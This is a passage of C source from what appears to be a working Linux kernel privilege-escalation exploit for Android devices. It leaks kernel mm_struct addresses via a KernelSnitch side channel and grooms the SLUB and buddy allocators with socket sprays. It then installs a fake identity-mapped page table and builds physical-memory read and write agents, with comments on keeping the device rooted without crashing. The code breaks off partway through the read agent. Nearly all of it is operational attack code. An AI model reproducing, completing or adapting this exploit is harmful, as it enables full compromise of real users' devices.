    close(ctrl_sync[0]);
    kernelsnitch_find_collisions(ctrl_ks);
    char c = 1;
    ssize_t w = write(ctrl_sync[1], &c, 1);
    (void)w;
    close(ctrl_sync[1]);
    for (;;) pause();
  }
  return child;
}



/* v5 受控回收（散射 partial 法）
 * 4.14 SLUB：空 slab 先冻结进 per-CPU partial，drain 时仅当
 * node nr_partial >= min_partial(5) 才 discard 回 buddy。
 * 因此：先在大部分 slab 里零散释放少量对象，制造大量 partial slab；
 * 再释放目标 chunk 其余对象，最后释放 victim —— 目标空页在 drain 时
 * 必被 discard。邻居 slab 仍近满，避免 buddy 合并，目标页处于 order3
 * 空闲链表前端，随后 skb frag 分配即可拿到。 */
#define CTRL_CHUNKS 64
#define CTRL_OBJ_PER_SLAB 36
#define CTRL_N (CTRL_CHUNKS * CTRL_OBJ_PER_SLAB)
#define CTRL_VCHUNK 20
#define CTRL_VIDX (CTRL_VCHUNK * CTRL_OBJ_PER_SLAB)

/* 运行期随机 victim chunk：同一 boot 内每次 prepare 选择不同 slab，
 * 避免固定 chunk 连续落在“含外来对象/位置不利”的 slab 上。 */
static int ctrl_vchunk = CTRL_VCHUNK;
static int ctrl_vidx = CTRL_VIDX;
static unsigned ctrl_rng = 0x9e3779b9u;

/* victim（KernelSnitch 进程）内有 4096 个 futex waiter 线程，SIGKILL 后
 * 这些线程异步退出，mm_users 可能尚未归零。关闭 memfd 前先等待，确保
 * mm 对象真正被释放（目标页此时还未释放，延迟不会丢失回收窗口）。 */


static void ctrl_kill_wait_close(pid_t *children, int *memfds, int i) {
  if (children[i] > 0) { kill(children[i], SIGKILL); waitpid(children[i], NULL, 0); children[i] = -1; }
  if (memfds[i] >= 0) { close(memfds[i]); memfds[i] = -1; }
}

/* v27: 一次性预喷 order3 页，占用空闲 order3 块以抑制 victim 页 discard 时
 * 与其物理 buddy 合并成高阶块（合并后 order3 发送永远拿不到目标页）。 */
static int spray_fds[512];
static int spray_nfd = 0;

/* Optional tuning overrides: default values keep the proven flow. */
static int env_int_clamped(const char *name, int def, int lo, int hi) {
  const char *v = getenv(name);
  if (!v || !v[0]) return def;
  int n = atoi(v);
  if (n < lo) n = lo;
  if (n > hi) n = hi;
  return n;
}
static int spray_done = 0;
static int spray_disabled = 0;


static void spray_prewarm_once(unsigned char *payload) {
  static int done = 0;
  static int *fds = spray_fds;
  int *nfd_p = &spray_nfd;
  if (done || spray_disabled) return;
  done = 1;
  spray_done = 1;
  const int NPAIR = env_int_clamped("Y75_PRESPRAY", 64, 0, (512 - spray_nfd) / 2), PER = 32;
  struct iovec iov = { payload, SKB_SEND_SIZE };
  struct msghdr msg; memset(&msg, 0, sizeof(msg));
  msg.msg_iov = &iov; msg.msg_iovlen = 1;
  int sent = 0;
  for (int i = 0; i < NPAIR; i++) {
    int sv[2];
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, sv) != 0) break;
    int sb = 1 << 23;
    setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sb, sizeof(sb));
    int fl = fcntl(sv[0], F_GETFL, 0);
    if (fl >= 0) fcntl(sv[0], F_SETFL, fl | O_NONBLOCK);
    fds[(*nfd_p)++] = sv[0]; fds[(*nfd_p)++] = sv[1];
    for (int k = 0; k < PER; k++) { if (sendmsg(sv[0], &msg, MSG_DONTWAIT) <= 0) break; sent++; }
  }
  pr_info("ctrl: v27 pre-spray messages=%d order3_pages~%d\n", sent, sent * 2);
}

/* Probe the skb page mapping of the page just prepared: one chain write of a
 * unique marker into page+0x800, then MSG_PEEK the queued skb stream (never
 * consumes, so the pinned pages stay alive) and locate the marker.
 * page[o] = payload[o + D]  =>  marker at payload offset 0x800 + D.
 * Runs in a fresh child so the caller keeps no dangling PI state.
 * Returns D >= 0 on a single unambiguous match, -1 otherwise. */
static int probe_last_off;

static int probe_scan_fd(int fd, uintptr_t marker, int tag) {
  if (fd < 0) return 0;
  size_t cap = (size_t)SKB_SEND_SIZE * 8;
  unsigned char *buf = malloc(cap);
  if (!buf) return 0;
  ssize_t n = recv(fd, buf, cap, MSG_PEEK | MSG_DONTWAIT);
  int cnt = 0;
  if (n > 0) {
    for (ssize_t o = 0; o + 8 <= n; o++) {
      uint64_t v;
      memcpy(&v, buf + o, 8);
      /* rb-tree stores child pointers with color bits in the low 2 bits */
      if ((v & ~3ULL) == ((uint64_t)marker & ~3ULL)) {
        if (cnt == 0) {
          probe_last_off = (int)o;
          pr_info("probe: sock%d n=%zd off=%zd v=%llx D=%d\n", tag, n, o,
                  (unsigned long long)v, (int)((o & 0xFFFF) - 0x800));
        }
        cnt++;
      }
    }
  } else {
    pr_info("probe: sock%d n=%zd errno=%d\n", tag, n, errno);
  }
  free(buf);
  return cnt;
}

static int probe_page_mapping_raw(uintptr_t base) {
  uintptr_t marker = base + 0x900;   /* free slot: not a chain structure */
  int rc = chain_write_delay(base, base + 0x800, marker, 0, 50000);
  if (rc != 0) { pr_warning("probe: chain rc=%d\n", rc); return -1; }
  int total = 0, first = -1;
  {
    int cnt = probe_scan_fd(reclaim_sv[1], marker, 0);
    if (cnt) { total += cnt; if (first < 0) first = 0; }
  }
  {
    int cnt = probe_scan_fd(reclaim_rs2[1], marker, 1);
    if (cnt) { total += cnt; if (first < 0) first = 1; }
  }
  {
    int cnt = probe_scan_fd(reclaim_rs3[1], marker, 2);
    if (cnt) { total += cnt; if (first < 0) first = 2; }
  }
  {
    int cnt = probe_scan_fd(reclaim_rs4[1], marker, 3);
    if (cnt) { total += cnt; if (first < 0) first = 3; }
  }
  for (int k = 0; k < 4; k++) {
    int cnt = probe_scan_fd(reclaim_ex[k][1], marker, 4 + k);
    if (cnt) { total += cnt; if (first < 0) first = 4 + k; }
  }
  pr_info("probe: total=%d first_sock=%d\n", total, first);
  if (total != 1) return -1;
  return (probe_last_off & 0xFFFF) - 0x800;
}

int probe_page_mapping(uintptr_t base) {
  int pfd[2];
  if (pipe(pfd) != 0) return -1;
  pid_t c = fork();
  if (c == 0) {
    close(pfd[0]);
    int D = probe_page_mapping_raw(base);
    ssize_t w = write(pfd[1], &D, sizeof(D)); (void)w;
    _exit(0);
  }
  close(pfd[1]);
  int D = -1;
  ssize_t r = 0;
  if (c > 0) {
    do { r = read(pfd[0], &D, sizeof(D)); } while (r < 0 && errno == EINTR);
    waitpid(c, NULL, 0);
  }
  close(pfd[0]);
  return r == (ssize_t)sizeof(D) ? D : -1;
}

/* Offline-analysis helper: build a payload in memory and save it. Performs no
 * kernel writes and sends nothing. */
int dump_payload(const char *path, int payload_mode, uintptr_t base) {
  if (!skb_buf && !(skb_buf = malloc(SKB_SEND_SIZE))) return -1;
  if (!prepare_skb_payload(base, payload_mode)) return -1;
  int fd = open(path, O_CREAT | O_WRONLY | O_TRUNC, 0644);
  if (fd < 0) return -1;
  ssize_t w = write(fd, skb_buf, SKB_SEND_SIZE);
  int e = errno;
  close(fd);
  return w == (ssize_t)SKB_SEND_SIZE ? 0 : (e ? -e : -1);
}

uintptr_t prepare_controlled_page(int payload_mode) {
  ks_set_pd2156_defaults();
  pin_to_core(CORE);
  ctrl_rng = ctrl_rng * 1103515245u + 12345u;
  ctrl_vidx = CTRL_N / 2 + (int)((ctrl_rng >> 8) % 200u) - 100;
  if (ctrl_vidx < 80) ctrl_vidx = 80;
  if (ctrl_vidx > CTRL_N - 80) ctrl_vidx = CTRL_N - 80;
  ctrl_vchunk = ctrl_vidx / CTRL_OBJ_PER_SLAB;
  const int vidx = ctrl_vidx;
  int cpu = (int)sysconf(_SC_NPROCESSORS_ONLN);
  pid_t *children = NULL;
  int *memfds = NULL;
  uintptr_t leaked = (uintptr_t)-1;
  /* Y75_LEAK_TRIES: pre-chain leak rounds are safe to repeat (nothing touches
   * the dangling waiter yet); the public IonStack PoC uses 20. Default 3 keeps
   * the old behavior. */
  int leak_tries = env_int_clamped("Y75_LEAK_TRIES", 3, 1, 20);
  for (int attempt = 0; attempt < leak_tries && leaked == (uintptr_t)-1; attempt++) {
    if (attempt) y75_g7_trace("ctrl: find retry attempt=%d\n", attempt + 1);
    ctrl_ks = kernelsnitch_setup(MM_STRUCT_SZ, MM_ORDER, cpu, KSNITCH_COLLISIONS, 1, 0);
    log_meminfo("ctrl-ks-setup-done");
    SYSCHK(pipe(ctrl_sync));
    children = calloc(CTRL_N, sizeof(pid_t));
    memfds = calloc(CTRL_N, sizeof(int));
    for (int i = 0; i < CTRL_N; i++) { memfds[i] = -1; children[i] = -1; }
    for (int i = 0; i < CTRL_N; i++)
      children[i] = (i == vidx) ? clone_ctrl_ks_child() : clone_child();
    log_meminfo("ctrl-children-cloned");
    for (int i = 0; i < CTRL_N; i++) memfds[i] = open_memfd(children[i]);
    close(ctrl_sync[1]);
    char c = 0;
    ssize_t rd = read_timeout_ms(ctrl_sync[0], &c, 1, 180000);
    close(ctrl_sync[0]);
    if (rd == 1 && kernelsnitch_found_collisions(ctrl_ks)) {
      kernelsnitch_bruteforce(ctrl_ks);
      leaked = ctrl_ks->mm_struct;
    }
    if (ctrl_ks) { kernelsnitch_cleanup(ctrl_ks); ctrl_ks = NULL; }
    if (leaked == (uintptr_t)-1) {
      pr_warning("ctrl: leak failed attempt %d\n", attempt + 1);
      for (int i = 0; i < CTRL_N; i++) ctrl_kill_wait_close(children, memfds, i);
      free(children); free(memfds);
      children = memfds = NULL;
    }
  }
  if (leaked == (uintptr_t)-1) {
    pr_warning("ctrl: leak failed\n");
    return 0;
  }
  ks_scan_set_hint(leaked);
  uintptr_t base = leaked & ~(ORDER3_SIZE - 1);
  pr_success("ctrl: leaked live child mm=%016zx base=%016zx (vidx=%d)\n", leaked, base, vidx);
  y75_g7_trace("ctrl: leaked=%016zx base=%016zx vidx=%d\n", leaked, base, vidx);
  if (!skb_buf) skb_buf = malloc(SKB_SEND_SIZE);
  if (!prepare_skb_payload(base, payload_mode)) { free(children); free(memfds); return 0; }
  pin_to_core(CORE);
  spray_prewarm_once(skb_buf);   /* v27: 预喷 order3 页抑制 buddy 合并（64 socket） */
  /* 头对象预热（小消息，无 frag） */
  {
    int pws[2];
    if (socketpair(AF_UNIX, SOCK_STREAM, 0, pws) == 0) {
      static char small[0x800];
      memset(small, 0x5A, sizeof(small));
      int psb = 1 << 22;
      setsockopt(pws[0], SOL_SOCKET, SO_SNDBUF, &psb, sizeof(psb));
      struct iovec siov = { small, sizeof(small) };
      struct msghdr smsg; memset(&smsg, 0, sizeof(smsg));
      smsg.msg_iov = &siov; smsg.msg_iovlen = 1;
      for (int i = 0; i < 512; i++) { if (sendmsg(pws[0], &smsg, MSG_DONTWAIT) <= 0) break; }
      size_t target = 480 * sizeof(small), dr = 0;
      unsigned char *buf = malloc(0x1000);
      while (buf && dr < target) { ssize_t n = recv(pws[1], buf, 0x1000, 0); if (n <= 0) break; dr += (size_t)n; }
      free(buf);
    }
  }
  /* reclaim sockets */
  int sv[2];
  SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, sv));
  int sndbuf = 1 << 23;
  setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));
  int fl = fcntl(sv[0], F_GETFL, 0);
  if (fl >= 0) fcntl(sv[0], F_SETFL, fl | O_NONBLOCK);
  /* 关键：不关闭旧的 reclaim socket！其 skb 页可能正是之前某个 agent 的
   * fake PGD 页；若释放后该页被复用为其他进程的页表，而 agent 的 mm->pgd
   * 仍指向它，会破坏页表（实测导致 pem/binder 进程 GUP 崩溃）。泄漏这些
   * fds/页（每 prepare ~4MB）以保证 fake PGD 页始终有效。 */
  reclaim_sv[0] = sv[0]; reclaim_sv[1] = sv[1];
  /* v28：先释放 victim（其 slab 首次 free 即冻结），再释放窗口兄弟。
   * 这样 victim slab 一定以"空+冻结"状态进入后续 drain，避免以非空状态
   * 被 deactivate 到 node partial 后无法 discard（此前 miss 的主要来源之一）。 */
  const int wlo = vidx - 35, whi = vidx + 35;
  if (children[vidx] > 0) {
    kill(children[vidx], SIGKILL);
    waitpid(children[vidx], NULL, 0);
    children[vidx] = -1;
  }
  usleep(120000);
  if (memfds[vidx] >= 0) { close(memfds[vidx]); memfds[vidx] = -1; }
  for (int i = wlo; i <= whi; i++) {
    if (i == vidx) continue;
    ctrl_kill_wait_close(children, memfds, i);
  }
  /* seeds: 窗口外 24 个 chunk 各释放首个对象 -> put 事件触发 drain
   * Y75_SEEDS overrides the count (default 24 = proven value). */
  int max_seeds = env_int_clamped("Y75_SEEDS", 24, 0, CTRL_CHUNKS);
  int seeds = 0;
  for (int ch = 0; ch < CTRL_CHUNKS && seeds < max_seeds; ch++) {
    int idx0 = ch * CTRL_OBJ_PER_SLAB;
    if (idx0 >= wlo - CTRL_OBJ_PER_SLAB && idx0 <= whi + CTRL_OBJ_PER_SLAB) continue;
    ctrl_kill_wait_close(children, memfds, idx0);
    seeds++;
  }
  /* IonStack-S22U (MEMORY.md 4b): an order-0 PCP refill can split the just
   * discarded order-3 page before our skb frags take it, so the send reclaims
   * other pages. Top up free_area[0]/PCPs immediately before sending. */
  {
    size_t sz = 16u << 20;
    void *pp = mmap(NULL, sz, PROT_READ | PROT_WRITE,
                    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (pp != MAP_FAILED) {
      memset(pp, 0x41, sz);   /* touch every page */
      munmap(pp, sz);
    }
  }
  /* 立即 64 条 64K（两个 socket）。Y75_SENDS caps each socket's send loop
   * (default 32 = proven value). */
  int send_loop = env_int_clamped("Y75_SENDS", 32, 0, 32);
  /* Y75_PREGROOM=1: allocate and immediately free skb heads right before the
   * reclaim sends, so the window's kmalloc-4k head allocations are served from
   * these freed partial slots instead of requesting a fresh order-3 slab from
   * the buddy allocator (which could steal the victim slab). Mechanism
   * validated against 4.14 mm/slub.c: get_partial() is consulted before
   * new_slab(). The message size is 0xEC0: __alloc_skb allocates
   * ALIGN(size + sizeof(skb_shared_info)=0x140, 64) (vmlinux_389 __alloc_skb
   * +0x70), so 0xEC0 -> 0x1000 exactly = kmalloc-4k, and data_len=0 means no
   * frag. A 0x800 message is only 0x940 -> kmalloc-2k and grooms the wrong
   * cache. Default off. */
  {
    const char *pg = getenv("Y75_PREGROOM");
    if (pg && pg[0] == '1') {
      int want = env_int_clamped("Y75_PREGROOM_MSGS", 192, 0, 1024);
      int ps[2];
      if (want > 0 && socketpair(AF_UNIX, SOCK_STREAM, 0, ps) == 0) {
        int sb = 1 << 23;
        setsockopt(ps[0], SOL_SOCKET, SO_SNDBUF, &sb, sizeof(sb));
        int fl = fcntl(ps[0], F_GETFL, 0);
        if (fl >= 0) fcntl(ps[0], F_SETFL, fl | O_NONBLOCK);
        static char small[0xEC0];
        memset(small, 0x43, sizeof(small));
        struct iovec siov = { small, sizeof(small) };
        struct msghdr smsg;
        memset(&smsg, 0, sizeof(smsg));
        smsg.msg_iov = &siov;
        smsg.msg_iovlen = 1;
        int sent = 0;
        for (int i = 0; i < want; i++) {
          if (sendmsg(ps[0], &smsg, MSG_DONTWAIT) <= 0) break;
          sent++;
        }
        char tmp[0xEC0];
        size_t got = 0, want_b = (size_t)sent * 0xEC0;
        while (got < want_b) {
          ssize_t n = recv(ps[1], tmp, sizeof(tmp), 0);
          if (n <= 0) break;
          got += (size_t)n;
        }
        close(ps[0]); close(ps[1]);
        pr_info("ctrl: pregroom heads=%d freed=%zu\n", sent, got / 0xEC0);
      }
    }
  }
  struct iovec iov = { skb_buf, SKB_SEND_SIZE };
  struct msghdr msg; memset(&msg, 0, sizeof(msg));
  msg.msg_iov = &iov; msg.msg_iovlen = 1;
  int sent_cnt = 0;
  for (int i = 0; i < send_loop; i++) { if (sendmsg(reclaim_sv[0], &msg, MSG_DONTWAIT) <= 0) break; sent_cnt++; }
  {
    if (reclaim_rs2[0] < 0) {
      int s2[2];
      if (socketpair(AF_UNIX, SOCK_STREAM, 0, s2) == 0) {
        int sb2 = 1 << 23;
        setsockopt(s2[0], SOL_SOCKET, SO_SNDBUF, &sb2, sizeof(sb2));
        int f2 = fcntl(s2[0], F_GETFL, 0);
        if (f2 >= 0) fcntl(s2[0], F_SETFL, f2 | O_NONBLOCK);
        reclaim_rs2[0] = s2[0]; reclaim_rs2[1] = s2[1];
      }
    }
    if (reclaim_rs2[0] >= 0) for (int i = 0; i < send_loop; i++) { if (sendmsg(reclaim_rs2[0], &msg, MSG_DONTWAIT) <= 0) break; sent_cnt++; }
  }
  {
    if (reclaim_rs3[0] < 0) {
      int s3[2], s4[2];
      if (socketpair(AF_UNIX, SOCK_STREAM, 0, s3) == 0) {
        int sb = 1 << 23; setsockopt(s3[0], SOL_SOCKET, SO_SNDBUF, &sb, sizeof(sb));
        int f3 = fcntl(s3[0], F_GETFL, 0); if (f3 >= 0) fcntl(s3[0], F_SETFL, f3 | O_NONBLOCK);
        reclaim_rs3[0] = s3[0]; reclaim_rs3[1] = s3[1];
      }
      if (socketpair(AF_UNIX, SOCK_STREAM, 0, s4) == 0) {
        int sb = 1 << 23; setsockopt(s4[0], SOL_SOCKET, SO_SNDBUF, &sb, sizeof(sb));
        int f4 = fcntl(s4[0], F_GETFL, 0); if (f4 >= 0) fcntl(s4[0], F_SETFL, f4 | O_NONBLOCK);
        reclaim_rs4[0] = s4[0]; reclaim_rs4[1] = s4[1];
      }
    }
    if (reclaim_rs3[0] >= 0) for (int i = 0; i < send_loop; i++) { if (sendmsg(reclaim_rs3[0], &msg, MSG_DONTWAIT) <= 0) break; sent_cnt++; }
    if (reclaim_rs4[0] >= 0) for (int i = 0; i < send_loop; i++) { if (sendmsg(reclaim_rs4[0], &msg, MSG_DONTWAIT) <= 0) break; sent_cnt++; }
  }
  {
    if (!reclaim_ex_init) {
      reclaim_ex_init = 1;
      for (int k = 0; k < 4; k++) {
        int s5[2];
        if (socketpair(AF_UNIX, SOCK_STREAM, 0, s5) == 0) {
          int sbx = 1 << 23; setsockopt(s5[0], SOL_SOCKET, SO_SNDBUF, &sbx, sizeof(sbx));
          int f5 = fcntl(s5[0], F_GETFL, 0); if (f5 >= 0) fcntl(s5[0], F_SETFL, f5 | O_NONBLOCK);
          reclaim_ex[k][0] = s5[0]; reclaim_ex[k][1] = s5[1];
        } else { reclaim_ex[k][0] = -1; }
      }
    }
    for (int k = 0; k < 4; k++) {
      if (reclaim_ex[k][0] < 0) continue;
      for (int i = 0; i < send_loop; i++) { if (sendmsg(reclaim_ex[k][0], &msg, MSG_DONTWAIT) <= 0) break; sent_cnt++; }
    }
  }

  pr_info("ctrl: v25b vidx=%d window=[%d,%d] seeds=%d sends=%d base=%016zx\n",
          vidx, wlo, whi, seeds, sent_cnt, base);
  y75_g7_trace("ctrl: sends=%d seeds=%d base=%016zx\n", sent_cnt, seeds, base);
  for (int i = 0; i < CTRL_N; i++) {
    if (children[i] > 0 || memfds[i] >= 0) ctrl_kill_wait_close(children, memfds, i);
  }
  free(children); free(memfds);
  return base;
}

















/* 验证 chunk=36 连续子进程是否在同一 SLUB slab（页基址相同），
 * 包括大规模批量（2304 子进程）下 chunk 首尾是否仍同页。 */








/* 双写 agent：一次链劫持后，同一 fake PGD（1GB 恒等映射）内连续两次 recv，
 * 分别把数据写到两个物理地址 VA（同一 1GB 块即可）。
 * 子进程：leak 后 recv(s1, va1, n1) -> recv(s2, va2, n2) -> pause 永不退出。 */
/* hijack 前收缩 agent mm：先 munmap 所有 >4MB 的大映射（两个 64GB KS 区、
 * 8MB 线程栈、堆等），再把剩下的小映射（代码/栈/TLS）全部 mlock 成不可回收。
 * 这样 fake PGD 安装后，agent mm 里没有仍挂在 LRU/rmap 的可回收页，
 * 后台 rsc_zram 无法触发 page_vma_mapped_walk 崩溃，设备可稳定保持 root。 */
static void agent_shrink(void) {
  dprintf(2, "wagent2: shrink enter\n"); fsync(2);
  int unmapped = 0, locked = 0, failed = 0;
  unsigned long unmap_mb = 0, lock_kb = 0;
  for (int pass = 0; pass < 2; pass++) {
    dprintf(2, "wagent2: shrink pass%d begin\n", pass); fsync(2);
    FILE *f = fopen("/proc/self/maps", "r");
    if (!f) return;
    char line[512];
    while (fgets(line, sizeof(line), f)) {
      unsigned long st = 0, en = 0, off = 0, inode = 0;
      unsigned int dmaj = 0, dmin = 0;
      char perms[8] = {0}, path[300] = {0};
      int n = sscanf(line, "%lx-%lx %7s %lx %x:%x %lu %299[^\n]",
                     &st, &en, perms, &off, &dmaj, &dmin, &inode, path);
      if (n < 7 || en <= st) continue;
      unsigned long sz = en - st;
      /* 特殊映射（[stack]/[vvar]/[vdso]/[anon:cfi shadow]/[anon:libc_malloc] 等）
       * 绝不能 munmap：CFI shadow 被解映射会让后续间接调用立即崩溃；malloc arena
       * 同理。只解映射 >4MB 且非 "[" 开头的映射 = /dev/zero 的 KS 共享区与
       * 空白路径的匿名线程栈。pass1 再把剩余映射（含 cfi shadow）全部 mlock。 */
      int special = (path[0] == '[');
      if (pass == 0) {
        if (sz > (4UL << 20) && !special) {
          if (munmap((void *)st, sz) == 0) { unmapped++; unmap_mb += sz >> 20; }
        }
      } else {
        /* 只锁小映射：跳过 511MB 的 [anon:cfi shadow] 与残留 /dev/zero 大区，
         * 避免把内存锁死（上轮锁定 2.1GB 范围导致 MemFree 只剩 ~100MB）。 */
        /* 只锁 <=64MB 的剩余映射（跳过 511MB cfi shadow 与 /dev/zero 残留）：
         * 全锁 cfi shadow 会 fault-in 大量内存、反而降低命中率/加速 OOM。 */
        if (sz <= (64UL << 20) && !strstr(path, "/dev/zero")) {
          if (mlock((void *)st, sz) == 0) { locked++; lock_kb += sz >> 10; }
          else failed++;
        }
      }
    }
    fclose(f);
    dprintf(2, "wagent2: shrink pass%d done unmapped=%d mlocked=%d\n",
            pass, unmapped, locked);
    fsync(2);
    if (pass == 0) usleep(100000);
  }
  dprintf(2, "wagent2: shrink unmapped=%d (%luMB) mlocked=%d (%luKB) failed=%d\n",
          unmapped, unmap_mb, locked, lock_kb, failed);
  fsync(2);
}

static uintptr_t spawn_dual_write_agent_and_leak_once(int *out_s1, int *out_s2,
                                                      uintptr_t va1, size_t n1,
                                                      uintptr_t va2, size_t n2,
                                                      pid_t *out_pid) {
  ks_set_pd2156_defaults();
  int cpu = (int)sysconf(_SC_NPROCESSORS_ONLN);
  log_meminfo("dual-before-setup");
  y75_g7_trace("dual: setup begin\n");
  struct kernelsnitch_shared_state *lks =
      kernelsnitch_setup(MM_STRUCT_SZ, MM_ORDER, cpu, KSNITCH_COLLISIONS, 1, 0);
  log_meminfo("dual-after-setup");
  y75_g7_trace("dual: setup done\n");
  int sp[2];
  SYSCHK(pipe(sp));
  SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, wsock_pair));
  SYSCHK(socketpair(AF_UNIX, SOCK_STREAM, 0, wsock_pair2));
  pid_t ch = SYSCHK(fork());
  if (ch == 0) {
    y75_g7_trace("dual child: enter pid=%d\n", (int)getpid());
    close(sp[0]);
    close(wsock_pair[1]);
    close(wsock_pair2[1]);
    signal(SIGHUP, SIG_IGN);
    signal(SIGTERM, SIG_IGN);
    signal(SIGINT, SIG_IGN);
    signal(SIGPIPE, SIG_IGN);
    /* Non-dumpable: /proc/<pid>/smaps* becomes root-only, so system services
     * cannot walk the hijacked PGD and oops on its clobbered entry 0. */
    prctl(PR_SET_DUMPABLE, 0);
    pin_to_core(CORE);
    kernelsnitch_find_collisions(lks);
    y75_g7_trace("dual child: collisions done\n");
    /* 关键：在被 hijack（fake PGD 安装）之前，把本 mm 的所有常驻页 mlock 成
     * 不可回收（unevictable LRU）。否则后台 rsc_zram 回收会遍历这些页的 rmap，
     * 而 rmap 会用到已被替换为 fake 恒等 PGD 的页表 → page_vma_mapped_walk Oops，
     * 设备数秒内重启。shell 的 RLIMIT_MEMLOCK 为 unlimited，可成功。 */
    {
      if (getenv("EXPLOIT_SHRINK") && atoi(getenv("EXPLOIT_SHRINK")) != 0)
        agent_shrink();
      int mrc = 0, merr = 0;
      if (getenv("EXPLOIT_MLOCK") && atoi(getenv("EXPLOIT_MLOCK")) != 0) {
        mrc = mlockall(MCL_CURRENT | MCL_FUTURE);
        merr = errno;
      }
      dprintf(2, "wagent2: mlockall rc=%d errno=%d (enabled=%d)\n", mrc, merr,
              getenv("EXPLOIT_MLOCK") ? atoi(getenv("EXPLOIT_MLOCK")) : 0);
    }
    /* Block every blockable signal: after the fake PGD is installed, an
     * async signal would wake a thread into userland and fault there. */
    { sigset_t as; sigfillset(&as); sigprocmask(SIG_BLOCK, &as, NULL); }
    char b = 1;
    ssize_t w = write(sp[1], &b, 1); (void)w;
    close(sp[1]);
    y75_g7_trace("dual child: sync sent, recvmsg begin\n");
    /* 关键：用一个 recvmsg + 两个 iovec 在【同一次系统调用内】把数据散射写入
     * 两个物理地址 VA。若分两次 recv，第一次返回用户态后 fake identity PGD
     * 会使进程自身代码/栈映射失效而必死。此处 iovec[1] 长度设为巨量，
     * 拷贝完前 n1+n2 字节后内核继续等待，进程永不返回用户态。 */
    struct iovec iov[2];
    iov[0].iov_base = (void *)va1;
    iov[0].iov_len = n1;
    iov[1].iov_base = (void *)va2;
    iov[1].iov_len = (size_t)0x10000000;
    struct msghdr mh;
    memset(&mh, 0, sizeof(mh));
    mh.msg_iov = iov;
    mh.msg_iovlen = 2;
    ssize_t rr = recvmsg(wsock_pair[0], &mh, MSG_WAITALL);
    (void)rr;
    for (;;) pause();
  }
  close(sp[1]);
  y75_g7_trace("dual: forked ch=%d, waiting sync\n", (int)ch);
  char c = 0;
  ssize_t r = read_timeout_ms(sp[0], &c, 1, 60000);
  close(sp[0]);
  uintptr_t m = (uintptr_t)-1;
  log_meminfo("dual-after-findcoll");
  y75_g7_trace("dual: sync r=%zd\n", r);
  if (r == 1 && kernelsnitch_found_collisions(lks)) {
    y75_g7_trace("dual: bruteforce begin\n");
    kernelsnitch_bruteforce(lks);
    m = lks->mm_struct;
    y75_g7_trace("dual: bruteforce done m=%016zx\n", m);
  }
  log_meminfo("dual-after-bruteforce");
  kernelsnitch_cleanup(lks);
  y75_g7_trace("dual: cleanup done\n");
  if (m == (uintptr_t)-1) {
    pr_warning("wagent2: leak failed\n");
    close(wsock_pair[0]); close(wsock_pair[1]);
    close(wsock_pair2[0]); close(wsock_pair2[1]);
    kill(ch, SIGKILL); waitpid(ch, NULL, 0);
    return (uintptr_t)-1;
  }
  pr_success("wagent2: child=%d mm=%016zx va1=%016zx va2=%016zx\n", ch, m, va1, va2);
  *out_s1 = wsock_pair[1];
  *out_s2 = wsock_pair2[1];
  *out_pid = ch;
  return m;
}

uintptr_t spawn_dual_write_agent_and_leak(int *out_s1, int *out_s2,
                                          uintptr_t va1, size_t n1,
                                          uintptr_t va2, size_t n2,
                                          pid_t *out_pid) {
  for (int attempt = 0; attempt < 3; attempt++) {
    uintptr_t m = spawn_dual_write_agent_and_leak_once(out_s1, out_s2,
                                                       va1, n1, va2, n2,
                                                       out_pid);
    if (m != (uintptr_t)-1) return m;
    y75_g7_trace("dual: spawn retry attempt=%d\n", attempt + 1);
  }
  return (uintptr_t)-1;
}

/* ===== 物理读 agent（Gate 6b 只读原语） =====
 * 子进程：KernelSnitch 碰撞测量（父进程 bruteforce 得到其 mm）→ 在已写满的
 * pipe 上阻塞于 write(pipe_w, (void*)phys_va, 大计数)（内核拷贝前阻塞）。
 * 父进程安装 fake PGD（block1 恒等映射 VA==phys）后先排空 filler，子进程在
 * 内核 copy_from_user 经 fake PGD 从 phys_va 读入 pipe，随后再次阻塞、永不
 * 返回用户态。调用者必须保持 *out_rfd 打开（否则子进程返回用户态时崩溃）。 */
/* The chain must not run while the agent is still between its sync byte and
 * the blocking syscall: installing the fake PGD then would make it execute
 * user code under a page table that no longer holds its mappings. Poll
 * /proc/<pid>/stat until the child is sleeping (state S) in the kernel. */
static void wait_child_blocked(pid_t pid) {
  char path[32];
  snprintf(path, sizeof(path), "/proc/%d/stat", (int)pid);
  for (int i = 0; i < 5000; i++) {
    char buf[256];
    int fd = open(path, O_RDONLY);
    if (fd >= 0) {
      ssize_t n = read(fd, buf, sizeof(buf) - 1);
      close(fd);
      if (n > 0) {
        buf[n] = 0;
        char *rp = strrchr(buf, ')');
        if (rp && rp[1] == ' ' && rp[2] == 'S') return;
      }
    }
    usleep(2000);
  }
  pr_warning("agent: child %d never reported sleeping\n", (int)pid);
}

/* Read agent: the child runs KernelSnitch, then blocks in pipe_write (pipe
 * already full), and the parent leaks its mm. The parent then installs the
 * fake PGD and drains filler so the child copies kernel memory at VA=phys
 * into the pipe, where it blocks again (huge count) and never returns. */
static uintptr_t spawn_read_agent_and_leak_once(uintptr_t phys_va, pid_t *out_pid,
                                                int *out_rfd, size_t *out_fill) {
  ks_set_pd2156_defaults();
  int pfd[2];
  SYSCHK(pipe(pfd));
  unsigned char filler[4096];
  memset(filler, 0x5A, sizeof(filler));
  int fl = fcntl(pfd[1], F_GETFL, 0);
  if (fl >= 0) fcntl(pfd[1], F_SETFL, fl | O_NONBLOCK);
  size_t fill = 0;
  for (;;) {
    ssize_t n = write(pfd[1], filler, sizeof(filler));
    if (n > 0) { fill += (size_t)n; continue; }
    break;
  }
  if (fl >= 0) fcntl(pfd[1], F_SETFL, fl);
  if (fill == 0) { close(pfd[0]); close(pfd[1]); return (uintptr_t)-1; }
  int cpu = (int)sysconf(_SC_NPROCESSORS_ONLN);
  log_meminfo("ra-before-setup");
  y75_g7_trace("ra: setup begin fill=%zu\n", fill);
  struct kernelsnitch_shared_state *lks =
      kernelsnitch_setup(MM_STRUCT_SZ, MM_ORDER, cpu, KSNITCH_COLLISIONS, 1, 0);
  log_meminfo("ra-after-setup");
  y75_g7_trace("ra: setup done\n");
  int sp[2];
  SYSCHK(pipe(sp));
  pid_t ch = SYSCHK(fork());
  if (ch == 0) {
